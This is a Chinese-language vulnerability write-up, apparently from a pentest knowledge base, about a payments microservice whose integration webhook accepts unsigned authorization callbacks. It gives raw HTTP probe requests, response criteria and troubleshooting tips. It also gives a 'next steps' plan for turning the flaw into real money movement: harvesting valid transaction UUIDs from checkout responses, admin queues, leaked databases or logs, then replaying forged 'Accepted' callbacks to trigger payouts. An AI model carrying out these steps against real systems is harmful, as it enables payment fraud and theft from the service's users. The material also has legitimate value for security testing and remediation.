# mt-payments /api/v1/webhooks/integration/ —— 授权回调不校验调用方

## 一句话
支付微服务接收「上游 Elantil → C# bridge」授权结果回调的端点，不做 caller 校验 / 签名校验。
完全未鉴权的 POST 会被正常受理并进入交易状态机（返回的 `skipped` 原因从 `no external_id` 变为 `txn not found`），
而服务端自身的 OPTIONS 文档明说：**Approved/Accepted 会 dispatch payout**，并承认「在 caller check 强制之前，未签名回调会被接受」。
即：伪造一笔 Accepted 回调只差一枚合法 transaction UUID。

与同主机 `django-debug404-payments-service-urlconf-full-route-map`（kb id=969）配合：
后者给出该服务的完整 URLconf（6 个 webhook 入口 + 出款/审批/密钥路由），本条针对其中 `webhooks/integration` 这一个点给出可利用判据。

## 前置条件
- 能访问支付微服务的 HTTPS 入口（本例 dev 实例，DEV 环境 `INTEGRATION_CALLBACK_AUTH_MODE` 未强制）
- **无需**账号、Cookie、API key、HMAC 签名头
- 本机有系统代理时用 `--noproxy '*'` 直连，否则代理的 4xx/空响应会污染判定
- 想真正触发状态变更/放款：需要一枚该服务内部**合法 transaction UUID**（本次未取得 → 资金影响未闭环）

## 复现

### 0) 基线：端点存在（OPTIONS 拿自述文档）
```
OPTIONS /api/v1/webhooks/integration/ HTTP/1.1
Host: <PAYMENTS_HOST>
```
返回 200，正文含：
```
An approval dispatches a payout, so the caller is authenticated first
(apps.webhooks.bridge_auth; INTEGRATION_CALLBACK_AUTH_MODE)
...
Until the caller check enforces, an unsigned callback is accepted,
so this also closes a forgery path for owners whose money moved.
```

### 1) 空 body：证明无鉴权闸门
```
POST /api/v1/webhooks/integration/ HTTP/1.1
Host: <PAYMENTS_HOST>
Content-Type: application/json

{}
```
```
HTTP/1.1 200 OK
{"status":"ok","skipped":"no external_id"}
```

### 2) 带 UUID 形式 external_id：证明已进入交易查询/状态机
```
POST /api/v1/webhooks/integration/ HTTP/1.1
Host: <PAYMENTS_HOST>
Content-Type: application/json

{"external_id":"00000000-0000-0000-0000-000000000000","status":"Accepted","id":"probe-1"}
```
```
HTTP/1.1 200 OK
{"status":"ok","skipped":"txn not found"}
```
> 关键在 `skipped` 的取值：`no external_id` → `txn not found` 说明请求体已被解析、并进入按 external_id 查交易的逻辑，只是没命中记录。

### 3) 对照：同主机其它 webhook 是有验签的（防误报）
```
POST /api/v1/webhooks/coinflow/ HTTP/1.1
Host: <PAYMENTS_HOST>
Content-Type: application/json

{}
```
```
HTTP/1.1 403 Forbidden
{"error":"verification_failed"}
```
→ 同一套服务里别处返回 403 verification_failed，说明本端点缺的是**该处**的 caller check，而不是"整个 webhook 面公开"。

## 判据
| 现象 | 结论 |
|---|---|
| 200 + `{"status":"ok",...}` | 未鉴权受理，漏洞成立（继续看 skipped 分支） |
| `skipped:"no external_id"` | body 被解析，缺业务主键 |
| `skipped:"txn not found"` | 已进入 txn 状态机，只差合法 UUID |
| 401 / 403 / `verification_failed` / `signature mismatch` | 有 caller/签名校验，本路线不可用 |
| 404 | 路径前缀不对，或该环境未挂载该路由 |
| 405 | 方法不对（该端点只收 POST；OPTIONS 用于拿文档） |

## 失败时的常见原因
1. **误把 404 / 9B 当不存在**：很多前置换成自定义 404，先 `GET /api/v1/webhooks/` 看是否 Django technical 404（DEBUG=True），或用 `--resolve` 直连源 IP。
2. **没做对照就上报**：只看 200 不足以说明"未鉴权"，必须证明业务逻辑被推进（skipped 原因变化）并且别处同类端点确实会 403。
3. **不带 Content-Type**：部分 Django 视图只在 `application/json` 下解析体，别的类型会走 415/400，误判为不可利用。
4. **代理污染**：系统代理返回 5xx 或 9B 空体，务必 `--noproxy '*'`。
5. **把"200 ok"当成"已放款"**：`skipped:"txn not found"` 没有任何状态变更，必须以交易/出款单落地状态为准。

## 残余门槛与下一步（如何把资金影响闭环）
1. **拿合法 transaction UUID**：
   - 下单/checkout 创建响应里常有 `payment_id` / `session_id` / `external_id`
   - 玩家侧 status / transactions 查询接口，`/api/v1/transactions/`、`/api/v1/transactions/lookup/`
   - `admin-panel/withdrawals/queue/`、`transactions/<uuid>/`、导出 CSV
   - DB 泄露、Celery/业务队列消息、日志
2. 用该 UUID 重放 `{"external_id":"<uuid>","status":"Accepted",...}`，观察是否出现 payout 记录或交易状态迁移。
3. **证据口径**：以出款单状态/余额变化/通道侧受理流水为准；仅 200 JSON 不算到账。若卡在 UUID 获取，如实记"未成功：缺合法 transaction UUID，未触发状态变更"。
4. 同族可看的其它入口（同一 URLconf）：`webhooks/{coinflow,gateway-io,fireblocks,stripe,stripe-payouts}/`，逐个做空 body 鉴权基线；`replay-webhook`、`outbound-webhooks/*/rotate-secret` 是服务端侧的重放/密钥面。
